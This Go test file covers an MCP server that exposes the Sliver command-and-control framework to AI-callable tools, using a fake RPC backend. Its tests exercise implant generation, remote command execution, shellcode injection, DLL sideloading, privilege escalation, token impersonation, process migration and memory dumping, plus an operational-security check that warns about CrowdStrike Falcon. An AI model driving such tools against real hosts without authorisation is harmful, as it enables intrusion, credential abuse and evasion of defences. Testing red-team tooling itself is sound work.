package mcpserver

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/modelcontextprotocol/go-sdk/mcp"
	"google.golang.org/grpc"
)

type executionRPC struct {
	rpcpb.SliverRPCClient

	generateReq    *clientpb.GenerateReq
	regenerateReq  *clientpb.RegenerateReq
	builds         *clientpb.ImplantBuilds
	executeReq     *sliverpb.ExecuteReq
	assemblyReq    *sliverpb.ExecuteAssemblyReq
	taskReq        *sliverpb.TaskReq
	sideloadReq    *sliverpb.SideloadReq
	getSystemReq   *clientpb.GetSystemReq
	makeTokenReq   *sliverpb.MakeTokenReq
	runAsReq       *sliverpb.RunAsReq
	impersonateReq *sliverpb.ImpersonateReq
	revertReq      *sliverpb.RevToSelfReq
	migrateReq     *clientpb.MigrateReq
	terminateReq   *sliverpb.TerminateReq
	dumpReq        *sliverpb.ProcessDumpReq
	psReq          *sliverpb.PsReq
	sessions       *clientpb.Sessions
	processes      []*commonpb.Process
	responseErr    string
	migrateFailure bool
	rpcErr         error
	calls          []string
}

func (f *executionRPC) err() error { return f.rpcErr }
func (f *executionRPC) response() *commonpb.Response {
	if f.responseErr == "" {
		return &commonpb.Response{}
	}
	return &commonpb.Response{Err: f.responseErr}
}
func (f *executionRPC) Generate(_ context.Context, req *clientpb.GenerateReq, _ ...grpc.CallOption) (*clientpb.Generate, error) {
	f.generateReq = req
	f.calls = append(f.calls, "generate")
	return &clientpb.Generate{File: &commonpb.File{Name: "saved-build", Data: []byte{1, 2, 3}}}, f.err()
}
func (f *executionRPC) Regenerate(_ context.Context, req *clientpb.RegenerateReq, _ ...grpc.CallOption) (*clientpb.Generate, error) {
	f.regenerateReq = req
	return &clientpb.Generate{File: &commonpb.File{Name: req.ImplantName, Data: []byte{4, 5}}}, f.err()
}
func (f *executionRPC) ImplantBuilds(context.Context, *commonpb.Empty, ...grpc.CallOption) (*clientpb.ImplantBuilds, error) {
	return f.builds, f.err()
}
func (f *executionRPC) Execute(_ context.Context, req *sliverpb.ExecuteReq, _ ...grpc.CallOption) (*sliverpb.Execute, error) {
	f.executeReq = req
	f.calls = append(f.calls, "execute")
	return &sliverpb.Execute{Stdout: []byte("standard out"), Stderr: []byte("standard err"), Response: f.response()}, f.err()
}
func (f *executionRPC) ExecuteAssembly(_ context.Context, req *sliverpb.ExecuteAssemblyReq, _ ...grpc.CallOption) (*sliverpb.ExecuteAssembly, error) {
	f.assemblyReq = req
	f.calls = append(f.calls, "assembly")
	return &sliverpb.ExecuteAssembly{Output: []byte("assembly out"), Response: f.response()}, f.err()
}
func (f *executionRPC) Task(_ context.Context, req *sliverpb.TaskReq, _ ...grpc.CallOption) (*sliverpb.Task, error) {
	f.taskReq = req
	f.calls = append(f.calls, "shellcode")
	return &sliverpb.Task{Response: f.response()}, f.err()
}
func (f *executionRPC) Sideload(_ context.Context, req *sliverpb.SideloadReq, _ ...grpc.CallOption) (*sliverpb.Sideload, error) {
	f.sideloadReq = req
	f.calls = append(f.calls, "sideload")
	return &sliverpb.Sideload{Result: "sideload out", Response: f.response()}, f.err()
}
func (f *executionRPC) GetSystem(_ context.Context, req *clientpb.GetSystemReq, _ ...grpc.CallOption) (*sliverpb.GetSystem, error) {
	f.getSystemReq = req
	f.calls = append(f.calls, "get_system")
	return &sliverpb.GetSystem{Response: f.response()}, f.err()
}
func (f *executionRPC) MakeToken(_ context.Context, req *sliverpb.MakeTokenReq, _ ...grpc.CallOption) (*sliverpb.MakeToken, error) {
	f.makeTokenReq = req
	f.calls = append(f.calls, "make_token")
	return &sliverpb.MakeToken{Response: f.response()}, f.err()
}
func (f *executionRPC) RunAs(_ context.Context, req *sliverpb.RunAsReq, _ ...grpc.CallOption) (*sliverpb.RunAs, error) {
	f.runAsReq = req
	return &sliverpb.RunAs{Output: "run as out", Response: f.response()}, f.err()
}
func (f *executionRPC) Impersonate(_ context.Context, req *sliverpb.ImpersonateReq, _ ...grpc.CallOption) (*sliverpb.Impersonate, error) {
	f.impersonateReq = req
	return &sliverpb.Impersonate{Response: f.response()}, f.err()
}
func (f *executionRPC) RevToSelf(_ context.Context, req *sliverpb.RevToSelfReq, _ ...grpc.CallOption) (*sliverpb.RevToSelf, error) {
	f.revertReq = req
	return &sliverpb.RevToSelf{Response: f.response()}, f.err()
}
func (f *executionRPC) Migrate(_ context.Context, req *clientpb.MigrateReq, _ ...grpc.CallOption) (*sliverpb.Migrate, error) {
	f.migrateReq = req
	f.calls = append(f.calls, "migrate")
	return &sliverpb.Migrate{Success: !f.migrateFailure, Pid: req.Pid, Response: f.response()}, f.err()
}
func (f *executionRPC) Terminate(_ context.Context, req *sliverpb.TerminateReq, _ ...grpc.CallOption) (*sliverpb.Terminate, error) {
	f.terminateReq = req
	return &sliverpb.Terminate{Pid: req.Pid, Response: f.response()}, f.err()
}
func (f *executionRPC) ProcessDump(_ context.Context, req *sliverpb.ProcessDumpReq, _ ...grpc.CallOption) (*sliverpb.ProcessDump, error) {
	f.dumpReq = req
	f.calls = append(f.calls, "dump")
	return &sliverpb.ProcessDump{Data: []byte{9, 8, 7}, Response: f.response()}, f.err()
}
func (f *executionRPC) Ps(_ context.Context, req *sliverpb.PsReq, _ ...grpc.CallOption) (*sliverpb.Ps, error) {
	f.psReq = req
	return &sliverpb.Ps{Processes: f.processes, Response: f.response()}, f.err()
}
func (f *executionRPC) GetSessions(context.Context, *commonpb.Empty, ...grpc.CallOption) (*clientpb.Sessions, error) {
	return f.sessions, f.err()
}

func executionClient(t *testing.T, rpc *executionRPC) *mcpClientForExecution {
	t.Helper()
	t.Setenv("SLIVER_OPSEC_MODE", "silent")
	return &mcpClientForExecution{connectInventoryClient(t, &inventoryBackend{rpc: rpc}, nil), t}
}

// mcpClientForExecution keeps the tests' call sites compact without changing
// the production testing helpers shared with earlier tasks.
type mcpClientForExecution struct {
	session *mcp.ClientSession
	t       *testing.T
}

func (c *mcpClientForExecution) call(name string, arguments map[string]any) *mcp.CallToolResult {
	c.t.Helper()
	return callInventoryTool(c.t, c.session, name, arguments)
}

func binaryFixture(t *testing.T, name string, data []byte) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(path, data, 0o600); err != nil {
		t.Fatalf("write fixture: %v", err)
	}
	return path
}

func TestGenerateAndRegenerateMapGeneratedProtobufAndPrivateFiles(t *testing.T) {
	rpc := &executionRPC{}
	client := connectInventoryClient(t, &inventoryBackend{rpc: rpc}, nil)
	result := callInventoryTool(t, client, "sliver_generate", map[string]any{
		"c2_url": "192.0.2.10:443", "name": "saved-build", "save_path": "payload.bin",
	})
	output := decodeInventoryResult(t, result)
	req := rpc.generateReq
	if req == nil || req.Name != "saved-build" || req.Config.GOOS != "windows" || req.Config.GOARCH != "amd64" || req.Config.Format != clientpb.OutputFormat_SHELLCODE || !req.Config.IsShellcode || !req.Config.ObfuscateSymbols || req.Config.HTTPC2ConfigName != "default" {
		t.Fatalf("generate request = %#v", req)
	}
	if len(req.Config.C2) != 1 || req.Config.C2[0].URL != "https://192.0.2.10:443" {
		t.Fatalf("generate C2 = %#v", req.Config.C2)
	}
	path := output["save_path"].(string)
	if output["status"] != "generated" || output["name"] != "saved-build" || output["size_bytes"] != float64(3) || !filepath.IsAbs(path) {
		t.Fatalf("generate output = %#v", output)
	}
	data, err := os.ReadFile(path)
	if err != nil || !reflect.DeepEqual(data, []byte{1, 2, 3}) {
		t.Fatalf("generated file = %v, %v", data, err)
	}
	info, _ := os.Stat(path)
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("generated mode = %o", info.Mode().Perm())
	}

	result = callInventoryTool(t, client, "sliver_regenerate_implant", map[string]any{"implant_name": "old-build", "save_path": "regen.bin"})
	output = decodeInventoryResult(t, result)
	if rpc.regenerateReq.ImplantName != "old-build" || output["status"] != "regenerated" {
		t.Fatalf("regenerate req/output = %#v / %#v", rpc.regenerateReq, output)
	}
	if info, err = os.Stat(output["save_path"].(string)); err != nil || info.Mode().Perm() != 0o600 {
		t.Fatalf("regenerated file info = %#v, %v", info, err)
	}
}

func TestGenerateFormatsAndImplantBuilds(t *testing.T) {
	rpc := &executionRPC{builds: &clientpb.ImplantBuilds{Configs: map[string]*clientpb.ImplantConfig{
		"build-a": {GOOS: "linux", GOARCH: "arm64", Format: clientpb.OutputFormat_EXECUTABLE, C2: []*clientpb.ImplantC2{{URL: "https://example", Priority: 2}}},
	}}}
	client := connectInventoryClient(t, &inventoryBackend{rpc: rpc}, nil)
	for format, want := range map[string]struct {
		format  clientpb.OutputFormat
		shared  bool
		service bool
	}{"exe": {clientpb.OutputFormat_EXECUTABLE, false, false}, "shared": {clientpb.OutputFormat_SHARED_LIB, true, false}, "service": {clientpb.OutputFormat_SERVICE, false, true}} {
		result := callInventoryTool(t, client, "sliver_generate", map[string]any{"c2_url": "dns://example", "output_format": format, "skip_symbols": false})
		if result.IsError {
			t.Fatalf("format %s: %s", format, resultText(t, result))
		}
		config := rpc.generateReq.Config
		if config.Format != want.format || config.IsShellcode || config.IsSharedLib != want.shared || config.IsService != want.service || config.ObfuscateSymbols {
			t.Fatalf("format %s config = %#v", format, config)
		}
	}
	callsBefore := len(rpc.calls)
	invalid := callInventoryTool(t, client, "sliver_generate", map[string]any{"c2_url": "https://example", "output_format": "invalid"})
	if !invalid.IsError || !strings.Contains(resultText(t, invalid), "output_format") || len(rpc.calls) != callsBefore {
		t.Fatalf("invalid format result/calls = %q / %v", resultText(t, invalid), rpc.calls)
	}
	result := callInventoryTool(t, client, "sliver_implant_builds", nil)
	var rows []map[string]any
	if err := json.Unmarshal([]byte(resultText(t, result)), &rows); err != nil {
		t.Fatal(err)
	}
	if len(rows) != 1 || rows[0]["name"] != "build-a" || rows[0]["format"] != "EXECUTABLE" || rows[0]["c2"].([]any)[0].(map[string]any)["priority"] != float64(2) {
		t.Fatalf("build rows = %#v", rows)
	}
}

func TestExecuteQuotedArgumentsAndEmbeddedErrors(t *testing.T) {
	rpc := &executionRPC{}
	client := executionClient(t, rpc)
	result := client.call("sliver_execute", map[string]any{"session_id": "s1", "exe": "cmd.exe", "args": `/c echo "hello world"`})
	if result.IsError || resultText(t, result) != "[stdout]\nstandard out\n[stderr]\nstandard err" {
		t.Fatalf("execute result = %q", resultText(t, result))
	}
	if !reflect.DeepEqual(rpc.executeReq.Args, []string{"/c", "echo", "hello world"}) || !rpc.executeReq.Output || rpc.executeReq.Request.SessionID != "s1" {
		t.Fatalf("execute req = %#v", rpc.executeReq)
	}
	rpc.responseErr = "implant denied"
	result = client.call("sliver_execute", map[string]any{"session_id": "s1", "exe": "whoami"})
	if !result.IsError || resultText(t, result) != "implant denied" {
		t.Fatalf("embedded error = %#v %q", result, resultText(t, result))
	}
}

func TestBinaryExecutionAndSideloadRequests(t *testing.T) {
	rpc := &executionRPC{}
	client := executionClient(t, rpc)
	assembly := binaryFixture(t, "assembly.exe", []byte{0x4d, 0x5a})
	shellcode := binaryFixture(t, "payload.bin", []byte{0x90, 0xc3})
	dll := binaryFixture(t, "library.dll", []byte{1, 2})
	result := client.call("sliver_execute_assembly", map[string]any{"session_id": "s1", "assembly_path": assembly, "args": `"two words" tail`, "process": "notepad.exe", "is_dll": true})
	if result.IsError || !strings.Contains(resultText(t, result), "assembly out") || !reflect.DeepEqual(rpc.assemblyReq.Arguments, []string{"two words", "tail"}) || !rpc.assemblyReq.IsDLL || rpc.assemblyReq.Process != "notepad.exe" {
		t.Fatalf("assembly req/result = %#v / %q", rpc.assemblyReq, resultText(t, result))
	}
	result = client.call("sliver_execute_shellcode", map[string]any{"session_id": "s1", "shellcode_path": shellcode, "rwx_pages": true, "pid": 444})
	output := decodeInventoryResult(t, result)
	if !reflect.DeepEqual(rpc.taskReq.Data, []byte{0x90, 0xc3}) || !rpc.taskReq.RWXPages || rpc.taskReq.Pid != 444 || output["status"] != "injected" {
		t.Fatalf("shellcode req/output = %#v / %#v", rpc.taskReq, output)
	}
	result = client.call("sliver_sideload", map[string]any{"session_id": "s1", "dll_path": dll, "entry_point": "Run", "args": `"hello world"`, "process": "explorer.exe"})
	if result.IsError || rpc.sideloadReq.EntryPoint != "Run" || rpc.sideloadReq.ProcessName != "explorer.exe" || !reflect.DeepEqual(rpc.sideloadReq.Args, []string{"hello world"}) {
		t.Fatalf("sideload req/result = %#v / %q", rpc.sideloadReq, resultText(t, result))
	}
}

func TestTokenAndProcessRequests(t *testing.T) {
	rpc := &executionRPC{sessions: &clientpb.Sessions{Sessions: []*clientpb.Session{{ID: "s1", OS: "windows", Arch: "amd64", ActiveC2: "https://c2.example"}}}}
	client := executionClient(t, rpc)
	for name, args := range map[string]map[string]any{
		"sliver_get_system":        {"session_id": "s1", "process": "spoolsv.exe"},
		"sliver_make_token":        {"session_id": "s1", "username": "alice", "password": "secret"},
		"sliver_run_as":            {"session_id": "s1", "username": "bob", "password": "secret", "exe": "cmd.exe", "args": `/c "echo hi"`},
		"sliver_impersonate":       {"session_id": "s1", "username": `DOMAIN\alice`},
		"sliver_revert_to_self":    {"session_id": "s1"},
		"sliver_migrate":           {"session_id": "s1", "pid": 1234},
		"sliver_terminate_process": {"session_id": "s1", "pid": 4321, "force": true},
	} {
		if result := client.call(name, args); result.IsError {
			t.Fatalf("%s: %s", name, resultText(t, result))
		}
	}
	systemConfig := rpc.getSystemReq.Config
	if systemConfig == nil || systemConfig.GOOS != "windows" || systemConfig.GOARCH != "amd64" || systemConfig.Format != clientpb.OutputFormat_SHELLCODE || !systemConfig.IsShellcode || systemConfig.HTTPC2ConfigName != "default" || len(systemConfig.C2) != 1 || systemConfig.C2[0].URL != "https://c2.example" {
		t.Fatalf("get system config = %#v", systemConfig)
	}
	if rpc.getSystemReq.HostingProcess != "spoolsv.exe" || rpc.makeTokenReq.Domain != "." || rpc.makeTokenReq.LogonType != 9 {
		t.Fatalf("system/token = %#v / %#v", rpc.getSystemReq, rpc.makeTokenReq)
	}
	if rpc.runAsReq.Args != `/c "echo hi"` || rpc.runAsReq.Domain != "." || rpc.impersonateReq.Username != `DOMAIN\alice` || rpc.revertReq.Request.SessionID != "s1" {
		t.Fatalf("runas/token = %#v / %#v / %#v", rpc.runAsReq, rpc.impersonateReq, rpc.revertReq)
	}
	config := rpc.migrateReq.Config
	if rpc.migrateReq.Pid != 1234 || config.GOOS != "windows" || config.GOARCH != "amd64" || config.Format != clientpb.OutputFormat_SHELLCODE || !config.IsShellcode || config.HTTPC2ConfigName != "default" || len(config.C2) != 1 || config.C2[0].URL != "https://c2.example" {
		t.Fatalf("migrate req = %#v", rpc.migrateReq)
	}
	if rpc.terminateReq.Pid != 4321 || !rpc.terminateReq.Force {
		t.Fatalf("terminate req = %#v", rpc.terminateReq)
	}
}

func TestProcessDumpWritesPrivateLocalOutput(t *testing.T) {
	rpc := &executionRPC{}
	client := executionClient(t, rpc)
	result := client.call("sliver_process_dump", map[string]any{"session_id": "s1", "pid": 555, "save_to": "memory.dmp"})
	output := decodeInventoryResult(t, result)
	if rpc.dumpReq.Pid != 555 || output["status"] != "dumped" || output["size_bytes"] != float64(3) {
		t.Fatalf("dump req/output = %#v / %#v", rpc.dumpReq, output)
	}
	path := output["save_path"].(string)
	data, err := os.ReadFile(path)
	if err != nil || !reflect.DeepEqual(data, []byte{9, 8, 7}) {
		t.Fatalf("dump file = %v, %v", data, err)
	}
	info, _ := os.Stat(path)
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("dump mode = %o", info.Mode().Perm())
	}
}

func TestOPSECWarnBlockAndSilent(t *testing.T) {
	for _, test := range []struct {
		mode    string
		blocked bool
		calls   int
	}{{"warn", false, 1}, {"block", true, 0}, {"silent", false, 1}} {
		t.Run(test.mode, func(t *testing.T) {
			rpc := &executionRPC{processes: []*commonpb.Process{{Executable: "CSFalconService.exe"}}, sessions: &clientpb.Sessions{Sessions: []*clientpb.Session{{ID: "s1", OS: "windows", Arch: "amd64", ActiveC2: "https://c2.example"}}}}
			client := connectInventoryClient(t, &inventoryBackend{rpc: rpc}, nil)
			t.Setenv("SLIVER_OPSEC_MODE", test.mode)
			result := callInventoryTool(t, client, "sliver_get_system", map[string]any{"session_id": "s1"})
			text := resultText(t, result)
			if result.IsError != test.blocked || len(rpc.calls) != test.calls {
				t.Fatalf("result/calls = %#v / %v", result, rpc.calls)
			}
			if test.mode != "silent" && (!strings.Contains(text, "CrowdStrike Falcon") || !strings.Contains(text, "CSFalconService.exe")) {
				t.Fatalf("warning = %q", text)
			}
			if test.mode == "block" && !strings.Contains(text, "OPSEC BLOCKED") {
				t.Fatalf("block = %q", text)
			}
		})
	}
}

func TestGenerateValidatesAndPreservesC2Schemes(t *testing.T) {
	for raw, want := range map[string]string{
		"mtls://c2.example:8888":  "mtls://c2.example:8888",
		"wg://c2.example:53":      "wg://c2.example:53",
		"dns://c2.example":        "dns://c2.example",
		"namedpipe://./pipe/test": "namedpipe://./pipe/test",
		"tcp://c2.example:8080":   "tcp://c2.example:8080",
		"c2.example:443":          "https://c2.example:443",
	} {
		t.Run(want, func(t *testing.T) {
			rpc := &executionRPC{}
			client := connectInventoryClient(t, &inventoryBackend{rpc: rpc}, nil)
			result := callInventoryTool(t, client, "sliver_generate", map[string]any{"c2_url": raw})
			if result.IsError || rpc.generateReq.Config.C2[0].URL != want {
				t.Fatalf("C2 %q result/request = %q / %#v", raw, resultText(t, result), rpc.generateReq)
			}
		})
	}
	for _, raw := range []string{"ftp://c2.example", "https://", "://bad", "http://bad host"} {
		t.Run("invalid_"+raw, func(t *testing.T) {
			rpc := &executionRPC{}
			backend := &inventoryBackend{rpc: rpc}
			client := connectInventoryClient(t, backend, nil)
			result := callInventoryTool(t, client, "sliver_generate", map[string]any{"c2_url": raw})
			if !result.IsError || backend.doCalls != 0 {
				t.Fatalf("invalid C2 %q result/calls = %q / %d", raw, resultText(t, result), backend.doCalls)
			}
		})
	}
}

func TestGenerateRejectsEmptyC2HostnameWithoutRPC(t *testing.T) {
	for _, raw := range []string{"https://:443", "https://user@:443"} {
		t.Run(raw, func(t *testing.T) {
			rpc := &executionRPC{}
			backend := &inventoryBackend{rpc: rpc}
			client := connectInventoryClient(t, backend, nil)
			result := callInventoryTool(t, client, "sliver_generate", map[string]any{"c2_url": raw})
			if !result.IsError || !strings.Contains(resultText(t, result), "hostname") || backend.doCalls != 0 {
				t.Fatalf("empty hostname %q result/calls = %q / %d", raw, resultText(t, result), backend.doCalls)
			}
		})
	}
}

func TestMigrateRejectsZeroPIDAndUnsuccessfulResult(t *testing.T) {
	newClient := func(rpc *executionRPC) (*mcpClientForExecution, *inventoryBackend) {
		backend := &inventoryBackend{rpc: rpc}
		return &mcpClientForExecution{connectInventoryClient(t, backend, nil), t}, backend
	}
	rpc := &executionRPC{}
	client, backend := newClient(rpc)
	t.Setenv("SLIVER_OPSEC_MODE", "silent")
	result := client.call("sliver_migrate", map[string]any{"session_id": "s1", "pid": 0})
	if !result.IsError || !strings.Contains(resultText(t, result), "pid") || backend.doCalls != 0 {
		t.Fatalf("zero PID result/calls = %q / %d", resultText(t, result), backend.doCalls)
	}

	rpc = &executionRPC{migrateFailure: true, sessions: &clientpb.Sessions{Sessions: []*clientpb.Session{{ID: "s1", ActiveC2: "mtls://c2"}}}}
	client, _ = newClient(rpc)
	result = client.call("sliver_migrate", map[string]any{"session_id": "s1", "pid": 1234})
	if !result.IsError || strings.Contains(resultText(t, result), `"status": "migrated"`) {
		t.Fatalf("unsuccessful migration reported success: %q", resultText(t, result))
	}
}

func TestBinaryExecutionValidatesLocalFilesBeforeOPSEC(t *testing.T) {
	for _, tool := range []struct {
		name    string
		pathKey string
	}{
		{name: "sliver_execute_assembly", pathKey: "assembly_path"},
		{name: "sliver_execute_shellcode", pathKey: "shellcode_path"},
		{name: "sliver_sideload", pathKey: "dll_path"},
	} {
		for _, test := range []struct {
			name string
			path string
		}{{name: "empty", path: ""}, {name: "missing", path: filepath.Join(t.TempDir(), "missing.bin")}} {
			t.Run(tool.name+"/"+test.name, func(t *testing.T) {
				rpc := &executionRPC{processes: []*commonpb.Process{{Executable: "CSFalconService.exe"}}}
				backend := &inventoryBackend{rpc: rpc}
				client := connectInventoryClient(t, backend, nil)
				t.Setenv("SLIVER_OPSEC_MODE", "block")
				result := callInventoryTool(t, client, tool.name, map[string]any{"session_id": "s1", tool.pathKey: test.path})
				if !result.IsError || !strings.Contains(resultText(t, result), tool.pathKey) || strings.Contains(resultText(t, result), "OPSEC BLOCKED") {
					t.Fatalf("local path result = %q, want actual %s error before OPSEC", resultText(t, result), tool.pathKey)
				}
				if backend.doCalls != 0 {
					t.Fatalf("invalid local path caused %d RPC calls", backend.doCalls)
				}
			})
		}
	}
}

func TestBinaryExecutionParsesArgumentsBeforeOPSEC(t *testing.T) {
	for _, tool := range []struct {
		name    string
		pathKey string
	}{{name: "sliver_execute_assembly", pathKey: "assembly_path"}, {name: "sliver_sideload", pathKey: "dll_path"}} {
		t.Run(tool.name, func(t *testing.T) {
			rpc := &executionRPC{processes: []*commonpb.Process{{Executable: "CSFalconService.exe"}}}
			backend := &inventoryBackend{rpc: rpc}
			client := connectInventoryClient(t, backend, nil)
			t.Setenv("SLIVER_OPSEC_MODE", "block")
			path := binaryFixture(t, "input.bin", []byte{1})
			result := callInventoryTool(t, client, tool.name, map[string]any{"session_id": "s1", tool.pathKey: path, "args": `"unterminated`})
			if !result.IsError || strings.Contains(resultText(t, result), "OPSEC BLOCKED") || backend.doCalls != 0 {
				t.Fatalf("invalid args result/RPC calls = %q / %d", resultText(t, result), backend.doCalls)
			}
		})
	}
}

func TestSilentOPSECStillRequiresSessionIDWithoutRPC(t *testing.T) {
	rpc := &executionRPC{}
	backend := &inventoryBackend{rpc: rpc}
	client := connectInventoryClient(t, backend, nil)
	t.Setenv("SLIVER_OPSEC_MODE", "silent")
	result := callInventoryTool(t, client, "sliver_execute_assembly", map[string]any{"session_id": "", "assembly_path": "unused.exe"})
	if !result.IsError || resultText(t, result) != "session_id is required" || backend.doCalls != 0 {
		t.Fatalf("silent empty ID result/calls = %q / %d", resultText(t, result), backend.doCalls)
	}
}

func TestWriteArtifactRejectsDirectoryAndFinalSymlinkEscape(t *testing.T) {
	workDir := t.TempDir()
	outside := t.TempDir()
	service := &Service{workDir: workDir}
	if err := os.Symlink(outside, filepath.Join(workDir, "escape")); err != nil {
		t.Skipf("symlinks unavailable: %v", err)
	}
	if _, err := service.writeArtifact("escape/payload.bin", "implant.bin", []byte("bad")); err == nil {
		t.Fatal("directory symlink escape was accepted")
	}
	if _, err := os.Stat(filepath.Join(outside, "payload.bin")); !os.IsNotExist(err) {
		t.Fatalf("directory symlink target was written: %v", err)
	}
	target := filepath.Join(outside, "target.bin")
	if err := os.WriteFile(target, []byte("original"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, filepath.Join(workDir, "payload.bin")); err != nil {
		t.Fatal(err)
	}
	if _, err := service.writeArtifact("payload.bin", "implant.bin", []byte("overwritten")); err == nil {
		t.Fatal("final symlink was accepted")
	}
	data, err := os.ReadFile(target)
	if err != nil || string(data) != "original" {
		t.Fatalf("final symlink target changed: %q, %v", data, err)
	}
}

func TestWriteArtifactRejectsNestedSymlinkBeforeCreatingDirectories(t *testing.T) {
	workDir := t.TempDir()
	outside := t.TempDir()
	service := &Service{workDir: workDir}
	if err := os.Symlink(outside, filepath.Join(workDir, "escape")); err != nil {
		t.Skipf("symlinks unavailable: %v", err)
	}
	if _, err := service.writeArtifact("escape/newdir/payload.bin", "implant.bin", []byte("bad")); err == nil {
		t.Fatal("nested directory symlink escape was accepted")
	}
	if _, err := os.Stat(filepath.Join(outside, "newdir")); !os.IsNotExist(err) {
		t.Fatalf("nested output directory was created outside WorkDir: %v", err)
	}
}

func TestExecutionTransportError(t *testing.T) {
	rpc := &executionRPC{rpcErr: errors.New("rpc unavailable")}
	client := executionClient(t, rpc)
	result := client.call("sliver_execute", map[string]any{"session_id": "s1", "exe": "whoami"})
	if !result.IsError || resultText(t, result) != "rpc unavailable" {
		t.Fatalf("transport result = %#v", result)
	}
}
